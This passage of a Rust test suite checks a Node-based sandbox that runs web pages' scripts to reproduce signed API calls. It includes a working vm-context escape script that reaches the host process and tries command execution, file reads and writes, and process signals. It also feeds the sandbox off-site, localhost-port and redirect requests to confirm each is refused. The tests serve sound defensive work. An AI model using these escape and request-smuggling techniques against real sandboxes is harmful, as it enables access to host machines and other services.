    /// calls them, and one of those scripts may name another — the loader a worker's bundle is written with.
    #[test]
    fn a_workers_import_scripts_ride_the_line_and_run_in_order() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (function () {
                var w = new Worker('/worker.js');
                w.onmessage = function (e) {
                    fetch('/api/search', { method: 'POST', headers: { 'x-imports': e.data }, body: '{}' });
                };
                w.postMessage('go');
            })();
        "#.into())];
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            let body = match r.url.path() {
                "/worker.js" => "importScripts('/lib-a.js', '/lib-b.js'); self.onmessage = function () { self.postMessage(self.order + '|' + self.extra); };",
                "/lib-a.js" => "self.order = 'a';",
                "/lib-b.js" => "importScripts('/lib-c.js'); self.order = (self.order || '') + 'b';",
                "/lib-c.js" => "self.extra = 'c';",
                _ => return Err("not asked".into()),
            };
            Ok(crate::trace::Exchange {
                method: "GET".into(), url: r.url.clone(), request_headers: vec![], request_body: None, status: 200,
                response_headers: vec![("content-type".into(), "text/javascript".into())],
                response_body: Some(body.into()), response_mime: "text/javascript".into(), resource_type: None, main_frame: None,
            })
        };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, Some(&mut net)).expect("the page's signed call");
        let got = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-imports")).map(|(_, v)| v.as_str());
        assert_eq!(got, Some("ab|c"), "{:?}", signed.headers);
    }


    /// A page's code often starts on the page events: the sandbox fires DOMContentLoaded and load, so a producer that
    /// signs then does sign.
    #[test]
    fn a_producer_that_starts_on_page_events_still_signs() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            window.addEventListener('DOMContentLoaded', function () {
                fetch('/api/search', { method: 'POST', headers: { 'x-d': 'ready' }, body: '{}' });
            });
        "#.into())];
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let signed = sign_with(Some("node"), 400, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, None).expect("the page's signed call");
        let got = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-d")).map(|(_, v)| v.as_str());
        assert_eq!(got, Some("ready"));
    }


    /// The data layer over the markup: the bundle's start-up asks its own config, the walk's answer is on the route, and
    /// the call is signed with what that answer said — with no line at all (a net that refuses everything).
    #[test]
    fn a_recorded_answer_boots_the_bundle_without_a_line() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (async function () {
                var r = await fetch('/restapi/getAppConfig.json', { method: 'POST', body: '{}' });
                var cfg = await r.json();
                fetch('/api/search', { method: 'POST', headers: { 'x-sig': cfg.sig, 'x-cid': cfg.head.ClientID }, body: '{}' });
            })();
        "#.into())];
        let answers = vec![crate::signing::Answer {
            url: "https://shop.example/restapi/getAppConfig.json".into(),
            status: 200,
            mime: "application/json".into(),
            body: r#"{"sig":"cfg-1","head":{"ClientID":"cid-9"}}"#.into(),
        }];
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let mut net = |_r: &Request| -> Result<crate::trace::Exchange, String> { Err("the line is not used".into()) };
        let signed = run(Some("node"), 600, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, &answers, Some(&mut net), false).expect("the page's signed call");
        let got = |n: &str| signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case(n)).map(|(_, v)| v.as_str());
        assert_eq!(got("x-sig"), Some("cfg-1"));
        assert_eq!(got("x-cid"), Some("cid-9"));
    }


    /// The page's own inline scripts run first, in document order, before the bundles the tags name: the config a
    /// bundle reads is written there, not in a script it loads.
    #[test]
    fn an_inline_script_the_page_carries_runs_before_the_bundles() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let html = r#"<html><head>
            <script>window.CFG = { sig: 'inline-1' };</script>
            <script src="https://cdn.shop.example/app.js"></script>
        </head></html>"#;
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            fetch('/api/search', { method: 'POST', headers: { 'x-sig': (window.CFG || {}).sig || 'none' }, body: '{}' });
        "#.into())];
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let signed = sign_with(Some("node"), 400, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), html, &serde_json::Value::Null, None).expect("the page's signed call");
        let got = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-sig")).map(|(_, v)| v.as_str());
        assert_eq!(got, Some("inline-1"));
    }

    /// A page that makes no call at the path asked for answers nothing: the call then goes to the browser, as it
    /// always has.
    #[test]
    fn a_page_that_makes_no_call_at_the_path_answers_nothing() {
        if !available() {
            eprintln!("no signing runtime: skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            fetch('/api/elsewhere', { method: 'POST', headers: { 'x-sig': 'other' }, body: '{}' });
        "#.into())];
        let asked = request("POST", "https://shop.example/api/search", Some(r#"{"q":"kettle"}"#));
        assert!(sign_with(Some("node"), 200, &bundle, "https://shop.example/search?q=kettle", &asked, "", &Storage::default(), "", &serde_json::Value::Null, None).is_none());
    }

    /// What is on a page's global: no `require`, a `process` that is the stub a bundle's feature test reads and nothing
    /// more, and a `Buffer` and hashes that are its own context's. Not that the page is held in its context: the
    /// functions the harness hands it are still the runtime's (`a_page_that_gets_out_of_its_context_...`).
    #[test]
    fn a_pages_global_has_no_require_and_its_buffer_and_hashes_are_its_contexts_own() {
        if !held() {
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (function () {
                var tried = function (f) { try { return String(f()); } catch (e) { return 'threw'; } };
                var found = {
                    require: typeof require,
                    process: Object.keys(process).sort().join(','),
                    env: Object.keys(process.env).length,
                    pid: typeof process.pid,
                    binding: typeof process.binding,
                    mainModule: typeof process.mainModule,
                    child_process: tried(function () { return typeof require('child_process').execSync; }),
                    fs: tried(function () { return typeof require('fs').readFileSync; }),
                    buffer: tried(function () { return Buffer.constructor('return typeof process.pid')(); }),
                    hash: tried(function () { return crypto.createHash.constructor('return typeof process.pid')(); }),
                    base64: tried(function () { return Buffer.from('hi').toString('base64'); }),
                    md5: tried(function () { return crypto.createHash('md5').update('abc').digest('hex'); }),
                };
                fetch('/api/search', { method: 'POST', headers: { 'x-found': JSON.stringify(found) }, body: '{}' });
            })();
        "#.into())];
        let asked = request("POST", "https://shop.example/api/search", None);
        let signed = sign_with(Some("node"), 200, &bundle, "https://shop.example/", &asked, "", &Storage::default(), "", &serde_json::Value::Null, None).expect("the page's call");
        let found: serde_json::Value = serde_json::from_str(signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-found")).map(|(_, v)| v.as_str()).unwrap_or_default()).expect("what the page found");
        assert_eq!(
            found,
            serde_json::json!({
                "require": "undefined", "process": "env,nextTick", "env": 0, "pid": "undefined", "binding": "undefined", "mainModule": "undefined",
                "child_process": "threw", "fs": "threw", "buffer": "undefined", "hash": "undefined",
                "base64": "aGk=", "md5": "900150983cd24fb0d6963f7d28e17f72",
            })
        );
    }

    /// A script that leaves its context by `via`, a function the harness put on its global (whose constructor is the
    /// runtime's own `Function`), and says in `found` what the runtime's `process` then let it do.
    fn breaks_out(via: &str, outside: &std::path::Path) -> String {
        let outside = serde_json::Value::String(outside.to_string_lossy().into_owned());
        format!(
            r#"
            var found = {{ out: false }};
            try {{
                var host = {via}.constructor('return process')();
                var need = function (name) {{ return host.getBuiltinModule ? host.getBuiltinModule(name) : host.mainModule.require(name); }};
                var tried = function (f) {{ try {{ f(); return 'done'; }} catch (e) {{ return String((e && e.code) || e); }} }};
                found = {{
                    out: typeof host.pid === 'number',
                    env: Object.keys(host.env).sort(),
                    spawn: tried(function () {{ need('child_process').execSync('echo out'); }}),
                    write: tried(function () {{ need('fs').writeFileSync('written.txt', 'x'); }}),
                    read: tried(function () {{ need('fs').readFileSync({outside}, 'utf8'); }}),
                    signals: [typeof host.kill, typeof host._kill, typeof host._debugProcess, typeof need('os').setPriority].join(' '),
                    sqlite: need('node:sqlite') ? tried(function () {{ var db = new (need('node:sqlite').DatabaseSync)({outside} + '.db'); db.exec('create table t(x)'); db.close(); }}) : 'gone',
                }};
            }} catch (e) {{ found.why = String(e); }}
            "#
        )
    }

    /// What a script that got out (`breaks_out`) must have found: a runtime started with none of the node's
    /// environment, with no child process, no file to write, no file to read but the run's own, and no way to signal
    /// another process. The script must have got out: one that didn't has shown nothing about what holds it.
    fn assert_contained(found: &serde_json::Value) {
        assert_eq!(found["out"], true, "the script did not reach the runtime's process, so nothing was tried: {found}");
        let kept = ["PATH", "SystemRoot", "UNBROWSE_DOM_MODULE", "UNBROWSE_SIGN_DEBUG", "__CF_USER_TEXT_ENCODING"];
        let env: Vec<&str> = found["env"].as_array().map(|a| a.iter().filter_map(|k| k.as_str()).collect()).unwrap_or_default();
        assert!(env.iter().all(|k| kept.contains(k)), "the child was started with the node's environment: {env:?}");
        for what in ["spawn", "write", "read"] {
            assert_eq!(found[what], "ERR_ACCESS_DENIED", "{what}: {found}");
        }
        // What the permission flags don't cover: a signal to another process (kill, the debugger's), its priority, and
        // the runtime's own SQLite, which opens and makes files with no leave from the model.
        assert_eq!(found["signals"], "undefined undefined undefined undefined", "{found}");
        assert_eq!(found["sqlite"], "gone", "{found}");
    }

    /// Clears a test's file outside the run's folder, and the database a script that got out may have made beside it.
    fn forget(file: &std::path::Path) {
        let _ = std::fs::remove_file(file);
        let _ = std::fs::remove_file(format!("{}.db", file.display()));
    }

    /// A runtime that refuses the permission flags, as a release before them does, under a name that isn't Node's.
    #[cfg(unix)]
    fn old_runtime(dir: &std::path::Path) -> std::path::PathBuf {
        use std::os::unix::fs::PermissionsExt;
        let old = dir.join("old-runtime");
        std::fs::write(&old, "#!/bin/sh\nfor a in \"$@\"; do case \"$a\" in --permission*|--allow-*) echo \"bad option: $a\" >&2; exit 9;; esac; done\nexec node \"$@\"\n").unwrap();
        std::fs::set_permissions(&old, std::fs::Permissions::from_mode(0o755)).unwrap();
        old
    }

    /// Whether the tests of what holds a script can run here. A machine whose runtime can be denied nothing skips
    /// them, except where they are required (`UNBROWSE_REQUIRE_PERMISSION_TESTS=1`): there it fails them, so a run
    /// that proved nothing is never read as one that passed.
    fn held() -> bool {
        let can = runtime().is_some_and(|r| permits(&r).is_some());
        if !can {
            assert!(std::env::var("UNBROWSE_REQUIRE_PERMISSION_TESTS").map_or(true, |v| v.trim() != "1"), "no runtime with a permission model on this machine, and these tests are required");
            eprintln!("no runtime with a permission model on this machine: what holds a script is not tested");
        }
        can
    }

    /// A file of the owner's, outside any run's folder.
    fn outside(name: &str) -> std::path::PathBuf {
        let file = std::env::temp_dir().join(format!("unbrowse-outside-{name}-{}.txt", std::process::id()));
        std::fs::write(&file, "the owner's").unwrap();
        file
    }

    /// A `vm` context is not a wall: a page that reaches the runtime's `process` through a function it was handed is
    /// out of it. The runtime it finds was started with nothing to give: see `assert_contained`.
    #[test]
    fn a_page_that_gets_out_of_its_context_cannot_touch_the_machine() {
        if !held() {
            return;
        }
        let file = outside("page");
        let script = format!("{}\nfetch('/api/search', {{ method: 'POST', headers: {{ 'x-found': JSON.stringify(found) }}, body: '{{}}' }});", breaks_out("setTimeout", &file));
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), script)];
        let asked = request("POST", "https://shop.example/api/search", None);
        let signed = sign_with(Some("node"), 200, &bundle, "https://shop.example/", &asked, "", &Storage::default(), "", &serde_json::Value::Null, None);
        forget(&file);
        let signed = signed.expect("the page's call");
        let found: serde_json::Value = serde_json::from_str(signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-found")).map(|(_, v)| v.as_str()).unwrap_or_default()).expect("what the page found");
        assert_contained(&found);
    }

    /// The same for a page with a line to the node, whose child is the one that may open the network: the line works,
    /// and the rest is still denied.
    #[test]
    fn a_page_with_a_line_to_the_node_that_gets_out_still_cannot_touch_the_machine() {
        if !held() {
            return;
        }
        let file = outside("line");
        let script = format!(
            "{}\nfetch('/api/config').then(function (r) {{ return r.json(); }}).then(function (c) {{ fetch('/api/search', {{ method: 'POST', headers: {{ 'x-key': c.key, 'x-found': JSON.stringify(found) }}, body: '{{}}' }}); }});",
            breaks_out("setTimeout", &file)
        );
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), script)];
        let asked = request("POST", "https://shop.example/api/search", None);
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            if r.url.path() != "/api/config" {
                return Err("not asked".into());
            }
            Ok(crate::trace::Exchange {
                method: "GET".into(), url: r.url.clone(), request_headers: vec![], request_body: None, status: 200,
                response_headers: vec![("content-type".into(), "application/json".into())],
                response_body: Some(r#"{"key":"K7"}"#.into()), response_mime: "application/json".into(), resource_type: None, main_frame: None,
            })
        };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/", &asked, "", &Storage::default(), "", &serde_json::Value::Null, Some(&mut net));
        forget(&file);
        let signed = signed.expect("the page's call");
        let header = |name: &str| signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case(name)).map(|(_, v)| v.as_str()).unwrap_or_default();
        assert_eq!(header("x-key"), "K7", "the page's line to the node answered");
        assert_contained(&serde_json::from_str(header("x-found")).expect("what the page found"));
    }

    /// The exchange a test's own site answers a page's ask with: where it was asked, and a body that says so.
    fn answered(r: &Request, status: u16, headers: Vec<(String, String)>) -> crate::trace::Exchange {
        crate::trace::Exchange {
            method: r.method.clone(), url: r.url.clone(), request_headers: vec![], request_body: None, status,
            response_headers: headers, response_body: Some(serde_json::json!({ "from": r.url.host_str() }).to_string()),
            response_mime: "application/json".into(), resource_type: None, main_frame: None,
        }
    }

    /// A page's script that asks for each of `asks` in turn and then makes its call, saying in `x-got` who answered
    /// each (`from` in the answer's body), or `nothing` where the node gave it no answer of the site's.
    fn asks_then_calls(asks: &[&str]) -> Bundle {
        let script = format!(
            r#"(async function () {{
                var got = [];
                for (var u of {}) {{
                    try {{ var r = await fetch(u); got.push(String((await r.json()).from || 'nothing')); }} catch (e) {{ got.push('failed'); }}
                }}
                fetch('/api/search', {{ method: 'POST', headers: {{ 'x-got': got.join(' ') }}, body: '{{}}' }});
            }})();"#,
            serde_json::json!(asks)
        );
        vec![("https://cdn.shop.example/app.js".into(), script)]
    }

    /// A page's line to the node carries its asks to its own site and to no other, whoever's route it is: a host
    /// outside the page's registrable domain is refused before the node's transport hears of it, a name that only
    /// ends in the site's text and an address on this machine included. (The page has a public name here: one with
    /// none has its own origin alone, `a_page_with_no_public_name_...`.)
    #[test]
    fn a_pages_line_to_the_node_reaches_its_own_site_and_no_other() {
        if !held() {
            return;
        }
        let bundle = asks_then_calls(&["https://api.example.com/a", "https://example.org/b", "https://example.com.evil.example.org/c", "http://127.0.0.1:7788/v1/health", "http://localhost:9222/json"]);
        let asked = request("POST", "https://www.example.com/api/search", None);
        let seen = std::cell::RefCell::new(Vec::new());
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            seen.borrow_mut().push(r.url.host_str().unwrap_or_default().to_string());
            Ok(answered(r, 200, vec![("content-type".into(), "application/json".into())]))
        };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://www.example.com/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, Some(&mut net)).expect("the page's call");
        let got = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-got")).map(|(_, v)| v.clone()).unwrap_or_default();
        let seen = seen.borrow();
        assert!(seen.iter().any(|h| h == "api.example.com"), "the page's own site answers: {seen:?}");
        assert!(seen.iter().all(|h| crate::identity::same_site(h, "example.com")), "the node was asked for another site's host: {seen:?}");
        // What the page was told: its own site's answer, and for every other host nothing of the node's.
        assert_eq!(got, "api.example.com nothing nothing nothing nothing");
    }

    /// A page with no public name (this machine, an address, a name on the owner's network) has a line to its own
    /// origin and nowhere else: another port of the same host is another service, a browser's debugging port or the
    /// node's own API among them.
    #[test]
    fn a_page_with_no_public_name_reaches_its_own_origin_and_no_other_port() {
        if !held() {
            return;
        }
        let bundle = asks_then_calls(&["http://127.0.0.1:8080/a", "http://127.0.0.1:9222/json", "http://127.0.0.1/c", "http://localhost:8080/d", "https://127.0.0.1:8080/e"]);
        let asked = request("POST", "http://127.0.0.1:8080/api/search", None);
        let seen = std::cell::RefCell::new(Vec::new());
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            seen.borrow_mut().push(r.url.origin().ascii_serialization());
            Ok(answered(r, 200, vec![("content-type".into(), "application/json".into())]))
        };
        let signed = sign_with(Some("node"), 12000, &bundle, "http://127.0.0.1:8080/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, Some(&mut net)).expect("the page's call");
        let got = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-got")).map(|(_, v)| v.clone()).unwrap_or_default();
        let seen = seen.borrow();
        assert!(seen.iter().all(|o| o == "http://127.0.0.1:8080"), "the node was asked for another origin: {seen:?}");
        assert_eq!(got, "127.0.0.1 nothing nothing nothing nothing");
    }

    /// An ask the site answers with a redirect is not followed, wherever it leads: the node's transport is asked for
    /// the one address the page named, and a transport that followed one anyway and landed off the site hands the
    /// page nothing of what it found there.
    #[test]
    fn a_pages_ask_that_is_redirected_is_refused() {
        if !held() {
            return;
        }
        let bundle = asks_then_calls(&["https://api.example.com/a", "https://api.example.com/moved", "https://api.example.com/moved-here", "https://api.example.com/followed"]);
        let asked = request("POST", "https://www.example.com/api/search", None);
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            Ok(match r.url.path() {
                "/moved" => answered(r, 302, vec![("location".into(), "https://example.org/x".into())]),
                "/moved-here" => answered(r, 307, vec![("location".into(), "/a".into())]),
                // A transport that followed the redirect itself: the exchange it hands back landed on another site.
                "/followed" => crate::trace::Exchange { url: "https://example.org/landed".parse().unwrap(), ..answered(r, 200, vec![]) },
                _ => answered(r, 200, vec![("content-type".into(), "application/json".into())]),
            })
        };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://www.example.com/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, Some(&mut net)).expect("the page's call");
        let got = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-got")).map(|(_, v)| v.clone()).unwrap_or_default();
        assert_eq!(got, "api.example.com nothing nothing nothing");
    }

    /// A page may ask the node for so much in one run and no more (`MOST_ASKS`, 256): each ask is a request made with
    /// the owner's session, and a page that queues thousands gets the rest refused, not sent.
    #[test]
    fn a_page_asks_the_node_for_no_more_than_a_run_may() {
        if !held() {
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            var all = [];
            for (var i = 0; i < 400; i++) all.push(fetch('/a?' + i).then(function (r) { return r.json(); }).then(function (v) { return v.from ? 1 : 0; }, function () { return 0; }));
            Promise.all(all).then(function (n) { fetch('/api/search', { method: 'POST', headers: { 'x-answered': String(n.reduce(function (a, b) { return a + b; }, 0)) }, body: '{}' }); });
        "#.into())];
        let asked = request("POST", "https://shop.example/api/search", None);
        let made = std::cell::Cell::new(0usize);
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            made.set(made.get() + 1);
            Ok(answered(r, 200, vec![("content-type".into(), "application/json".into())]))
        };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, Some(&mut net)).expect("the page's call");
        let count = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-answered")).map(|(_, v)| v.clone()).unwrap_or_default();
        assert!(made.get() <= 256, "the node made {} requests for one run of a page", made.get());
        assert_eq!(count, "256", "the asks within the run's share are answered");
    }

    /// A child standing in for a page's: a shell that writes `lines` to its answer and then waits, as a page still
    /// working does. Its answer's file, and the child with a pipe for its stdin.
    #[cfg(unix)]
    fn stand_in(dir: &std::path::Path, script: &str) -> (std::path::PathBuf, std::process::Child) {
        let out = dir.join("out.json");
        let child = Command::new("sh").args(["-c", script]).stdout(Stdio::from(std::fs::File::create(&out).unwrap())).stdin(Stdio::piped()).stderr(Stdio::null()).spawn().unwrap();
        (out, child)
    }

    /// The run's deadline holds while asks are still waiting: a page that queued more than the node can answer in the
    /// time it has is stopped at the deadline, and the asks not yet made are never made.
    #[cfg(unix)]
    #[test]
    fn the_line_stops_at_the_deadline_with_asks_still_waiting() {
        let dir = scratch_dir("deadline").unwrap();
        let (out, mut child) = stand_in(&dir, r#"i=1; while [ $i -le 30 ]; do printf '{"ask":%d,"method":"GET","url":"https://shop.example/a","headers":{}}\n' $i; i=$((i+1)); done; sleep 30"#);
        std::thread::sleep(std::time::Duration::from_millis(300));
        let made = std::cell::Cell::new(0usize);
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            made.set(made.get() + 1);
            std::thread::sleep(std::time::Duration::from_millis(100));
            Ok(answered(r, 200, vec![]))
        };
        let began = std::time::Instant::now();
        let _ = serve(&mut child, &out, &mut net, "https://shop.example/", began + std::time::Duration::from_millis(350));
        let took = began.elapsed();
        let ended = child.try_wait().ok().flatten().is_some();
        let _ = child.kill();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&dir);
        assert!(made.get() <= 5, "{} asks were made for a run whose time was up after three or four", made.get());
        assert!(took < std::time::Duration::from_secs(2), "the run went on {took:?} past a deadline of 350 ms");
        assert!(ended, "the child was left running past the deadline");
    }

    /// An answer is a page's calls, not a file to fill the disk or the node's memory with: a child whose answer grows
    /// past what one may be (`MOST_SAID`, 64 MB) is stopped, and nothing of it is read.
    #[cfg(unix)]
    #[test]
    fn an_answer_past_its_size_ends_the_run() {
        let dir = scratch_dir("size").unwrap();
        let (out, mut child) = stand_in(&dir, "head -c 70000000 /dev/zero; sleep 30");
        let began = std::time::Instant::now();
        let said = wait_out(&mut child, &out, began + std::time::Duration::from_secs(8));
        let took = began.elapsed();
        let _ = child.kill();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&dir);
        assert!(said.is_none(), "an answer of {} bytes was read", said.map(|s| s.len()).unwrap_or_default());
        assert!(took < std::time::Duration::from_secs(6), "the child wrote on for {took:?}");
    }

    /// A runtime is asked again when what its path leads to changes: a name re-pointed at a release that can't be held
    /// (an upgrade undone, a link moved) is not run on the word of the one that was there before.
    #[cfg(unix)]
    #[test]
    fn a_runtime_whose_path_now_leads_elsewhere_is_asked_again() {
        if !held() {
            return;
        }
        let dir = scratch_dir("moved").unwrap();
        let name = dir.join("runtime");
        std::os::unix::fs::symlink(runtime().unwrap(), &name).unwrap();
        let before = contained(&name.to_string_lossy(), &[]).is_some();
        std::fs::remove_file(&name).unwrap();
        std::os::unix::fs::symlink(old_runtime(&dir), &name).unwrap();
        let after = contained(&name.to_string_lossy(), &[]).is_some();
        let _ = std::fs::remove_dir_all(&dir);
        assert!(before, "the runtime this machine signs in was not held under another name");
        assert!(!after, "a runtime that can't be held was run on the word of the one its path led to before");
    }

    /// The bank's two scripts try a runtime exactly as the sandbox does, with the same flags and the same trial: they
    /// are copies (a shell script and a Python one can't share this file's), held to it here.
    #[test]
    fn the_bank_tries_a_runtime_as_the_sandbox_does() {
        assert!(HELD.contains(&"--permission") && HELD.contains(&"--no-experimental-sqlite"), "{HELD:?}");
        assert!(TRIED.contains(r#"getBuiltinModule("node:sqlite")"#), "the trial doesn't look for the runtime's SQLite");
        let bank = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../../test-banks/popular-sites");
        let shell = std::fs::read_to_string(bank.join("scratch-node.sh")).expect("scratch-node.sh");
        let python = std::fs::read_to_string(bank.join("run_bank.py")).expect("run_bank.py");
        for (name, script) in [("scratch-node.sh", &shell), ("run_bank.py", &python)] {
            assert!(script.contains(TRIED), "{name} tries a runtime at something else than the sandbox does");
        }
        assert!(shell.contains(&format!("{} -e \"$holds\"", HELD.join(" "))), "scratch-node.sh starts the trial with other flags than {HELD:?}");
        assert!(python.contains(&format!("RUNTIME_FLAGS = [{}]", HELD.map(|f| format!("\"{f}\"")).join(", "))), "run_bank.py starts the trial with other flags than {HELD:?}");
    }

    /// A runtime that can't be denied anything runs nothing: no page is booted in it, and the call falls back to the
    /// browser. Here, one that refuses the permission flags as a release before them does, under a name that isn't
    /// Node's.
    #[cfg(unix)]
    #[test]
    fn a_runtime_that_cannot_be_denied_runs_no_page() {
        if !held() {
            return;
        }
        let dir = scratch_dir("old").unwrap();
        let old = old_runtime(&dir);
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), "fetch('/api/search', { method: 'POST', body: '{}' });".into())];
        let asked = request("POST", "https://shop.example/api/search", None);
        let signed = sign_with(Some(&old.to_string_lossy()), 200, &bundle, "https://shop.example/", &asked, "", &Storage::default(), "", &serde_json::Value::Null, None);
        let _ = std::fs::remove_dir_all(&dir);
        assert!(signed.is_none(), "a page was run by a runtime that could be denied nothing");
    }

    /// The same for a generated program, which runs in a child of its own.
    #[test]
    fn a_program_that_gets_out_of_its_context_cannot_touch_the_machine() {
        if !held() {
            return;
        }
        let file = outside("program");
        let program = format!("function sign(ctx) {{ {} return JSON.stringify(found); }}", breaks_out("document.createElement", &file));
        let said = run_program(&program, &serde_json::json!({}), &serde_json::Value::Null, &Storage::default());
        forget(&file);
        assert_contained(&serde_json::from_str(&said.expect("the program's answer")).expect("what the program found"));
    }

    /// A generated program's `Buffer`, `crypto`, `require` and named hashes (`md5(text)` and the rest) are its own
    /// context's: they encode and hash as the runtime's do, and nothing reached through them is the runtime's (whose
    /// `process` no program can name).
    #[test]
    fn a_programs_bytes_and_hashes_are_its_own_contexts() {
        if !held() {
            return;
        }
        let program = r#"function sign(ctx) {
            var realm = function (x) { return x.constructor.constructor('return typeof process')(); };
            return JSON.stringify({
                buffer: Buffer.constructor('return typeof process')(),
                crypto: realm(crypto),
                require: require.constructor('return typeof process')(),
                required: realm(require('crypto')) + ' ' + realm(require('buffer')),
                digest: realm(crypto.createHash('md5').update('abc').digest()),
                md5: crypto.createHash('md5').update('abc').digest('hex'),
                hmac: crypto.createHmac('sha256', 'k').update('abc').digest('base64'),
                base64: Buffer.from('héllo', 'utf8').toString('base64'),
                text: Buffer.from('aGk=', 'base64').toString(),
                fs: (function () { try { require('fs'); return 'given'; } catch (e) { return 'refused'; } })(),
                named: [md5, sha1, sha256, sha512, hmacSha256, base64, base64url, hex].map(function (f) { return f.constructor('return typeof process')(); }).join(' '),
                md5_of: md5('abc'), sha1_of: sha1('abc'), sha256_of: sha256('abc'), sha512_of: sha512('abc'), hmac_of: hmacSha256('k', 'abc'),
                base64_of: base64('h\u00e9llo??'), base64url_of: base64url('h\u00e9llo??'), hex_of: hex('hi'),
                part: (function () { try { return Buffer.from('hello').toString('utf8', 1, 3); } catch (e) { return 'refused'; } })(),
            });
        }"#;
        let said = run_program(program, &serde_json::json!({}), &serde_json::Value::Null, &Storage::default()).expect("the program's answer");
        let found: serde_json::Value = serde_json::from_str(&said).unwrap();
        assert_eq!(
            found,
            serde_json::json!({
                "buffer": "undefined", "crypto": "undefined", "require": "undefined", "required": "undefined undefined", "digest": "undefined",
                "md5": "900150983cd24fb0d6963f7d28e17f72", "hmac": "NC5RnOCtbAOja5jus/HRMNtIE7nfTRFg7aSI1xLceO4=", "base64": "aMOpbGxv", "text": "hi", "fs": "refused",
                "named": "undefined undefined undefined undefined undefined undefined undefined undefined",
                "md5_of": "900150983cd24fb0d6963f7d28e17f72", "sha1_of": "a9993e364706816aba3e25717850c26c9cd0d89d",
                "sha256_of": "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
                "sha512_of": "ddaf35a193617abacc417349ae20413112e6fa4e89a97ea20a9eeee64b55d39a2192992a274fc1a836ba3c23a3feebbd454d4423643ce80e2a9ac94fa54ca49f",
                "hmac_of": "342e519ce0ad6c03a36b98eeb3f1d130db4813b9df4d1160eda488d712dc78ee",
                "base64_of": "aMOpbGxvPz8=", "base64url_of": "aMOpbGxvPz8", "hex_of": "6869",
                // A part of the bytes is asked for and not given: an answer to another question would be a wrong value.
                "part": "refused",
            })
        );
    }

    /// A run's folder holds the session's cookies and the line's token: nobody else on the machine can enter it, and
    /// nobody can guess its name to be there first.
    #[test]
    fn a_runs_folder_is_the_owners_alone_and_cannot_be_guessed() {
        let made = [scratch_dir("sign").unwrap(), scratch_dir("sign").unwrap()];
        let random = |d: &std::path::Path| d.file_name().unwrap().to_string_lossy().rsplit('-').next().unwrap().to_string();
        assert_ne!(random(&made[0]), random(&made[1]));
        for dir in &made {
            let name = random(dir);
            assert!(name.len() >= 32 && name.chars().all(|c| c.is_ascii_hexdigit()), "{}", dir.display());
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                assert_eq!(std::fs::metadata(dir).unwrap().permissions().mode() & 0o777, 0o700, "{}", dir.display());
            }
            let _ = std::fs::remove_dir_all(dir);
        }
    }

    /// A DOM module's own dependencies sit beside it: the child that loads it may read the `node_modules` it is in, or
    /// the module alone when it is in none.
    #[test]
    fn a_dom_modules_folder_is_what_its_child_may_read() {
        assert_eq!(dom_reads("/nowhere/dom/node_modules/a-dom"), vec![std::path::PathBuf::from("/nowhere/dom/node_modules")]);
        assert_eq!(dom_reads("/nowhere/a-dom.js"), vec![std::path::PathBuf::from("/nowhere/a-dom.js")]);
    }

    /// A node runs no door's page on its own until its owner says so, with `UNBROWSE_DOOR_PASS=1` and nothing else.
